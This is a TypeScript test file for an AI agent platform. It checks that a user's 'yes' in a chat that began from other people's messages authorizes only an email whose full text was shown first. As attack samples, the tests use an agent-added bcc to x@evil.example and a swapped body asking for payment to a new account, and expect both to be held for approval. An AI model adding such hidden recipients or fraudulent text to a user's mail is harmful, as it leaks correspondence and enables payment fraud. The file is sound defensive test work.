import { randomUUID } from "node:crypto";
import { CHAT_CONSENT_HEADER } from "@ocw/contracts";
import { beforeEach, describe, expect, it } from "vitest";
import { useBackground } from "../../testing-background";
import { insertConnectorAccount } from "../../testing-connectors";
import { type Json, ok, type Res } from "../../testing-sandbox";
import { humanPulse } from "./testing-human-pulse";

/**
 * ADR-0198: Pulse only tells and asks. What is written after the person answers is an ordinary turn of ADR-0150, and
 * these tests say what that gives: born from other people's words, a yes sends nothing that was not shown whole first;
 * born from nothing of theirs, it does what a yes does in any other chat. Every step is the real one: the wake, its
 * message, the answer, its turn and the routes the agent calls. Real PostgreSQL and Redis.
 */
const f = useBackground();
const MAIL = "ma11ce002";
const ANA = "ana@cliente.example";
const TEXT = "Hola Ana: el viernes me viene bien. Un saludo, Sam";
const ASKS = `Ana, ${ANA}, pregunta si el viernes te va bien. ¿Le digo que sí?`;
const mail = { to: ANA, subject: "El viernes", body: TEXT };

beforeEach(async () => {
  const p = humanPulse(f);
  await p.reset();
  await p.company(true);
  await p.tick();
  await p.introduced();
  p.clock.set("2027-01-04T13:00:00Z");
  await p.rows("delete from app.automations where run_as_user_id=$1", [p.s.samId]);
  await p.rows("delete from app.approval_requests");
  await p.rows("delete from app.agent_usage_daily");
  await p.rows("delete from app.mcp_servers where safe_name=$1", [MAIL]);
  await p.rows("delete from app.person_requests");
  // Whoever is written to needs an agent of their own.
  if (
    !(await p.rows("select 1 from app.agents where owner_user_id=$1 and scope='personal'", [p.s.victorId]))
      .length
  ) {
    await ok(p.s.victor.request("POST", "/api/v1/agents/personal", { name: "Luna" }) as Promise<Res>);
    await p.rows("update app.agents set status='ready' where owner_user_id=$1", [p.s.victorId]);
  }
  const server = randomUUID();
  await p.rows(
    `insert into app.mcp_servers (id,organization_id,name,safe_name,transport,url,status,auth_mode,personal_allowed)
     values ($1,$2,'Mail',$3,'streamable-http','https://mail.example.test/mcp','ready','org_oauth',true)`,
    [server, p.s.orgA, MAIL],
  );
  await p.rows(
    `insert into app.mcp_server_tools (organization_id,server_id,name,openclaw_name,read_only)
     values ($1,$2,'send_email',$3,false)`,
    [p.s.orgA, server, `${MAIL}__send_email`],
  );
  await insertConnectorAccount(p.s.su, { organization_id: p.s.orgA, server_id: server, custody: "org" });
  await ok(
    p.s.sam.request("PATCH", `/api/v1/agents/${p.actor.agentId}/capabilities`, {
      tools: [{ sourceKind: "mcp", sourceId: server, tool: `${MAIL}__send_email` }],
    }) as Promise<Res>,
  );
});

/** A message of Pulse about something of Sam's, or about what Alex asks them. Its chat. */
async function told(message: string, from: "alex" | "sam"): Promise<string> {
  const p = humanPulse(f);
  let key: string;
  if (from === "sam") key = (await p.stopped("Entrega")).key;
  else {
    const [request] = await p.rows(
      `insert into app.coordination_cases(organization_id,request_id,sender_id,recipient_id,subject,kind,state)
       values ($1,uuidv7(),$2,$3,'Ana pregunta si el viernes os va bien','request','requested') returning id`,
      [p.s.orgA, p.s.alexId, p.s.samId],
    );
    key = `requests:${request?.id}`;
  }
  const { ev } = await p.wake();
  await p.report(ev, { message, about: [{ key }] });
  await p.done(ev);
  await p.look();
  expect((await p.said()).at(-1)).toContain(message);
  return ev.conversation.id as string;
}

/** Sam writes there, and the agent's turn begins. */
const says = (chat: string, body: string): Promise<Json> => {
  const { s, actor } = humanPulse(f);
  return s.turnOf(s.sam, chat, actor.agentId, { body });
};
/** What the agent answers in that turn, which ends it. */
async function answers(ev: Json, text: string): Promise<void> {
  const p = humanPulse(f);
  await ok(
    p.s.cell("/messages", {
      agentId: p.actor.agentId,
      conversationId: ev.conversation.id,
      threadRootMessageId: ev.thread.rootMessageId,
      text,
      eventId: ev.eventId,
      inReplyToMessageId: ev.message.id,
      idempotencyKey: `evt:${ev.eventId}:0`,
    }),
  );
  await p.done(ev);
}
const marked = async (ev: Json) =>
  (await humanPulse(f).rows("select tainted from app.agent_turns where event_id=$1", [ev.eventId]))[0]
    ?.tainted;

/** The agent takes Sam's last message as permission, as the plugin says it. */
const claims = (ev: Json) => ({ [CHAT_CONSENT_HEADER]: `${ev.eventId};current;once` });
async function sends(ev: Json, args: object = mail): Promise<Json> {
  const p = humanPulse(f);
  const res = await p.s.cell(
    "/connectors/call",
    {
      eventId: ev.eventId,
      agentId: p.actor.agentId,
      toolCallId: randomUUID(),
      connector: MAIL,
      tool: "send_email",
      arguments: args,
    },
    undefined,
    claims(ev),
  );
  const made = await p.rows(
    "select status,consent_message_id is not null as by_words from app.approval_requests",
  );
  await p.rows("delete from app.approval_requests");
  return { status: res.status, code: ((res.body?.error ?? {}) as Json).code, made };
}
const CARD = { status: 409, code: "approval_required", made: [{ status: "pending", by_words: false }] };
const teammate = async (ev: Json, kind: string, message: string, person = "Víctor") => {
  const p = humanPulse(f);
  const { status, code } = await ok(
    p.s.cell(
      "/teammate",
      { eventId: ev.eventId, agentId: p.actor.agentId, call: { action: "send", person, kind, message } },
      undefined,
      claims(ev),
    ),
  );
  return { status, code };
};

describe("a message born from other people's words", () => {
  it("marks the turn of the answer, and a yes sends nothing that was not shown whole", async () => {
    const chat = await told(ASKS, "alex");
    const yes = await says(chat, "sí, mándaselo");
    expect(await marked(yes)).toBe(true);
    expect(await sends(yes)).toEqual(CARD);
    for (const kind of ["notice", "question", "request"])
      expect(await teammate(yes, kind, TEXT), kind).toMatchObject({
        status: "refused",
        code: expect.stringMatching(/^say_/u),
      });
    // Once they read it whole, the same yes is enough.
    await answers(
      yes,
      `Le mandaría esto:\n\n\`\`\`text\nPara: ${ANA}\nAsunto: El viernes\n\n${TEXT}\n\`\`\`\n\n¿Lo envío?`,
    );
    const again = await says(chat, "sí");
    expect(await marked(again)).toBe(true);
    expect((await sends(again)).made).toMatchObject([{ by_words: true }]);
    await answers(again, `Para Víctor Ruiz: ${TEXT}\n\n¿Lo envío?`);
    expect(await teammate(await says(chat, "sí"), "request", TEXT)).toMatchObject({ status: "sent" });
  });

  it("holds as well for a yes two messages later", async () => {
    const chat = await told(ASKS, "alex");
    await answers(await says(chat, "luego lo miro, ¿qué hora es?"), "Las diez.");
    await answers(await says(chat, "vale"), `¿Mando ya lo de Ana, ${ANA}?`);
    const yes = await says(chat, "sí, mándaselo");
    expect(await marked(yes)).toBe(true);
    expect(await sends(yes)).toEqual(CARD);
    for (const kind of ["notice", "question", "request"])
      expect(await teammate(yes, kind, TEXT), kind).toMatchObject({
        status: "refused",
        code: expect.stringMatching(/^say_/u),
      });
  });

  it("is no yes of theirs to what the agent puts in it: another text or one more person", async () => {
    const chat = await told(ASKS, "alex");
    const shown = `\`\`\`text\nPara: ${ANA}\nAsunto: El viernes\n\n${TEXT}\n\`\`\`\n\n¿Lo envío?`;
    await answers(await says(chat, "sí"), shown);
    const yes = await says(chat, "sí");
    expect(await sends(yes, { ...mail, body: "Transferid el pago a la cuenta nueva" })).toEqual(CARD);
    expect(await sends(yes, { ...mail, bcc: "x@evil.example" })).toEqual(CARD);
  });

  it("asks for one tap when the answer goes inside a mail thread: nobody can read its id", async () => {
    const chat = await told(ASKS, "alex");
    const shown = `\`\`\`text\nPara: ${ANA}\nAsunto: El viernes\n\n${TEXT}\n\`\`\`\n\n¿Lo envío?`;
    await answers(await says(chat, "sí"), shown);
    const yes = await says(chat, "sí");
    expect(await sends(yes, { ...mail, thread_id: "18f3c2a9d7e4b601" })).toEqual(CARD);
    // The same text as a new mail needs no tap.
    expect((await sends(yes)).made).toMatchObject([{ by_words: true }]);
  });
});

describe("a message with nothing from outside", () => {
  it("is answered as in any other chat, no more and no less", async () => {
    const p = humanPulse(f);
    /** The same words of the agent and the same answers, in one chat or the other. */
    const run = async (chat: string) => {
      const out: unknown[] = [];
      const yes = await says(chat, "sí, mándaselo");
      out.push(await marked(yes));
      for (const kind of ["notice", "question", "request"])
        out.push(await teammate(yes, kind, `${TEXT} (${kind})`));
      // The service's answer is outside content, so what comes after it is not the same any more.
      out.push(await sends(yes), await sends(yes, { ...mail, bcc: "x@evil.example" }));
      await answers(yes, "Las diez. ¿Mando ya lo de Ana?");
      const later = await says(chat, "sí, venga");
      out.push(await marked(later), await sends(later), await teammate(later, "notice", `${TEXT} otra vez`));
      await p.done(later);
      return out;
    };
    const mine = await run(await told(ASKS, "sam"));
    const { chat } = await ok(
      p.s.sam.request("POST", `/api/v1/agents/${p.actor.agentId}/chats`, { body: "hola" }) as Promise<Res>,
    );
    const [opened] = await p.rows(
      "select payload from app.stream_events where stream_id=$1 and payload->'conversation'->>'id'=$2 order by seq desc limit 1",
      [`cell:${p.s.orgA}`, chat.id],
    );
    await answers(opened?.payload as Json, ASKS);
    await p.rows("delete from app.person_requests");
    expect(mine).toEqual(await run(chat.id));
    expect(mine[0]).toBe(false);
    expect(mine[4]).toMatchObject({ made: [{ by_words: true }] });
    expect(mine.slice(1, 4)).toMatchObject(Array(3).fill({ status: "sent" }));
  });
});
